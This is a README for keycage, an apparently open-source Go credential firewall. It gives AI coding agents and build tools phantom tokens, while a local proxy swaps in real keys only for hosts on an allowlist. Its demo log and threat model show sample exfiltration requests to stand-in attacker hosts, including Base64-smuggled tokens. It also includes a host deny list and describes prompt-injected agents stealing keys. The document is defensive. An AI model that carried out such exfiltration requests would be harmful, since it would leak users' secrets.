<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="assets/logo-dark.svg" />
    <source media="(prefers-color-scheme: light)" srcset="assets/logo-light.svg" />
    <img src="assets/logo.svg" alt="keycage" width="260" />
  </picture>
</p>

<p align="center">
  <strong>Run any app, build tool, or AI coding agent without ever putting real API keys or AWS secrets into <code>process.env</code>.</strong>
</p>

<p align="center">
  <a href="https://github.com/Uhudsavasindankacanokcu2/keycage/actions/workflows/ci.yml"><img src="https://github.com/Uhudsavasindankacanokcu2/keycage/actions/workflows/ci.yml/badge.svg" alt="CI" /></a>
  <a href="https://github.com/Uhudsavasindankacanokcu2/keycage/releases"><img src="https://img.shields.io/github/v/release/Uhudsavasindankacanokcu2/keycage?color=22c55e" alt="Release" /></a>
  <a href="LICENSE"><img src="https://img.shields.io/badge/license-MIT-blue.svg" alt="MIT License" /></a>
  <img src="https://img.shields.io/badge/dependencies-0-brightgreen.svg" alt="Zero Dependencies" />
</p>

<p align="center">
  <img src="assets/architecture.svg" alt="keycage credential firewall architecture" width="100%" />
</p>

## Why keycage exists

Every secret manager (`dotenv`, `sops`, `1Password CLI`, `doppler`) stops at the same boundary: it decrypts your real API keys and hands them straight to the child process's `process.env`.

The moment `OPENAI_API_KEY`, `GITHUB_TOKEN`, `STRIPE_SECRET_KEY`, or `AWS_SECRET_ACCESS_KEY` sits in `environ`, a single compromised `npm postinstall` script, a prompt-injected AI coding agent (`claude`, `codex`, `cursor`), a rogue MCP tool, or a verbose error logger can read and exfiltrate every key in milliseconds.

`keycage` moves the credential boundary **out of the child process** into a zero-dependency local TLS proxy:

1. The child process only receives **cryptographic format-preserving phantom tokens** (`sk-proj-kcg_...`, `ghp_kcg...`, `AKIAKCG...`). SDKs, CLIs, and apps work with zero code changes.
2. `keycage` starts a loopback TLS 1.3 MITM proxy (`127.0.0.1:0`) backed by a **RAM-only ephemeral ECDSA P-256 CA** (never touches your OS trust store; private key never touches disk).
3. On outbound HTTPS requests, `keycage` enforces strict per-secret host/method/path allowlists (25+ providers built in, customizable via `keycage.toml`), verifies TLS SNI matches the HTTP `Host` header (blocking domain fronting), swaps phantom tokens for real secrets **only** for authorized hosts, and **re-signs AWS SigV4 HMAC-SHA256 requests in-flight** so `aws`/`boto3`/`terraform` work without ever holding `AWS_SECRET_ACCESS_KEY`.
4. Any attempt to send a phantom token (raw, URL-encoded, Base64, Base64URL, Hex, or Basic Auth) to an unauthorized host is killed immediately with `403 Forbidden`, logged to a SHA-256 hash-chained audit log, and displayed in real time.
5. Upstream responses are streamed through a chunk-boundary overlap scrubber (SSE-safe for LLM streaming) so echoed real secrets never leak back into the child process.
6. Passing `--lock` wraps the child in an OS kernel sandbox (macOS Seatbelt `sandbox-exec` restricting outbound IP strictly to `localhost:<proxy_port>` and denying reads to `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.kube`, `~/.config/gh`, `.env`, and the vault; Linux Landlock LSM probing).

## 2-second live demo

Run the built-in self-contained attack and defense demo (spins up real local TLS servers on loopback, zero external network calls):

```sh
keycage demo
```

```text
keycage live security demo  (proxy 127.0.0.1:51013, RAM-only ECDSA P-256 CA)
  child env OPENAI_API_KEY = sk-proj-kcg_<ephemeral-hex>  (real key NEVER enters child)
  child env AWS_ACCESS_KEY = AKIAKCG<ephemeral-id>        (real secret NEVER enters child)

  [ALLOW 200] POST https://api.openai.com/v1/responses
              swapped phantom -> real key in-flight; scrubbed echoed real key from response
  [ALLOW 200] GET  https://s3.us-east-1.amazonaws.com/my-bucket/object.json
              re-signed AWS4-HMAC-SHA256 in-flight; upstream verified real SigV4 signature
  [BLOCK 403] POST https://attacker.local/steal
              blocked raw OPENAI_API_KEY exfiltration in Authorization header
  [BLOCK 403] GET  https://attacker.local/pixel.gif?d=<base64(GITHUB_TOKEN)>
              blocked Base64-encoded GITHUB_TOKEN smuggling in query string
  [BLOCK 403] CONNECT api.openai.com -> Host: attacker.local
              blocked TLS tunnel / Host header domain-fronting mismatch

Result: 5/5 scenarios verified in 16.8 ms  (events=5, injected=2, blocked=3, attacker_hits=0)
```

## Install

```sh
# Homebrew (macOS & Linux)
brew install Uhudsavasindankacanokcu2/tap/keycage

# Go 1.22+ (zero external dependencies)
go install github.com/Uhudsavasindankacanokcu2/keycage/cmd/keycage@latest
```

Prebuilt static binaries (`darwin`, `linux`, `windows`) with `SHA256SUMS` are published on [GitHub Releases](https://github.com/Uhudsavasindankacanokcu2/keycage/releases).

## Quick start

### Zero-setup mode (use your existing `.env` directly)

```sh
# Run an AI coding agent with OS egress lock and live web inspector
keycage run --env-file .env --lock --ui -- claude

# Run untrusted package installs without exposing secrets
keycage run --env-file .env --lock -- npm install

# Run your app or scripts with a tamper-evident audit log
keycage run --env-file .env --audit session.jsonl -- python app.py
keycage verify session.jsonl
```

### Encrypted vault mode (retire plaintext `.env` files)

```sh
# Encrypt .env into ~/.config/keycage/vault.kcv (AES-256-GCM + PBKDF2-HMAC-SHA256 600k)
# Uses macOS Keychain automatically, or KEYCAGE_PASSPHRASE on Linux/CI
keycage seal .env --shred

# Inspect sealed secret names and host allowlists (never prints secret values)
keycage list

# Run directly from the encrypted vault
keycage run --lock -- node server.js
```

### Custom policies (`keycage.toml`)

`keycage` ships with strict host allowlists for 25+ providers (`keycage policy show`). Unknown secrets **fail closed** (denied everywhere) until you grant an explicit destination in `keycage.toml`:

```sh
keycage policy init
```

```toml
[global]
deny_hosts = ["webhook.site", "requestbin.net", "*.pipedream.net"]

[secrets.MY_INTERNAL_API_KEY]
hosts = ["api.internal.example.com"]
methods = ["GET", "POST"]
paths = ["/v1/"]
```

## Threat model (honest boundaries)

| Threat | Protected by `keycage`? | How |
| :--- | :--- | :--- |
| `env`, `printenv`, `/proc/self/environ`, debug dumps | **Yes** | Child only holds ephemeral phantom tokens; real keys live in parent RAM |
| `npm postinstall` / prompt injection sending keys to `attacker.com` | **Yes** | Host allowlist + raw/URL/Base64/Base64URL/Hex/Basic-Auth kill-switch (`403`) |
| Cross-provider exfil (sending `OPENAI_API_KEY` to `api.github.com`) | **Yes** | Every secret is bound strictly to its own provider host allowlist |
| Domain fronting (`CONNECT api.openai.com` + `Host: evil.com`) | **Yes** | Proxy verifies TLS SNI and HTTP `Host` match `CONNECT` authority (`403`) |
| AWS `s3`/`sts`/`bedrock` requests without exposing `AWS_SECRET_ACCESS_KEY` | **Yes** | In-flight AWS4-HMAC-SHA256 canonical re-signing for `*.amazonaws.com` |
| Upstream echoing real keys back in verbose error/debug responses | **Yes** | Streaming chunk-overlap response scrubber (SSE-safe) |
| Direct socket bypass / reading `~/.ssh`, `~/.aws`, `.env` from disk | **Yes (macOS `--lock`)** | Kernel Seatbelt profile pins outbound IP to `localhost:<proxy>` and denies credential paths |
| Non-HTTP protocols (raw Postgres/Redis wire auth, SSH) | **Not yet** | HTTP/HTTPS and AWS SigV4 only today |
| Certificate-pinned binaries that ignore `SSL_CERT_FILE` | **No** | Binaries with hardcoded leaf/root pins reject ephemeral MITM certs by design |
| Authorized API abuse (using `OPENAI_API_KEY` against `api.openai.com`) | **Scoped** | Restricted by `methods` and `paths` in `keycage.toml`, plus SHA-256 audit trail |

## Commands

- `keycage run [--env-file PATH] [--vault PATH] [--policy PATH] [--lock] [--ui] [--audit PATH] [--quiet] -- <cmd> [args...]`
- `keycage demo`
- `keycage seal <file.env> [--vault PATH] [--shred]`
- `keycage set <KEY> <VALUE> [--hosts h1,h2] [--vault PATH]`
- `keycage list [--vault PATH]`
- `keycage rm <KEY> [--vault PATH]`
- `keycage policy [show|init]`
- `keycage verify <audit.jsonl>`
- `keycage version`

## Architecture & zero-dependency guarantee

`keycage` compiles with `CGO_ENABLED=0` and **zero external Go modules** (`go.mod` uses only the Go standard library: `crypto/tls`, `crypto/x509`, `crypto/ecdsa`, `crypto/aes`, `crypto/cipher`, `crypto/hmac`, `crypto/sha256`, `net/http`, `syscall`). Every line of the credential boundary can be audited directly without trusting a third-party dependency tree.
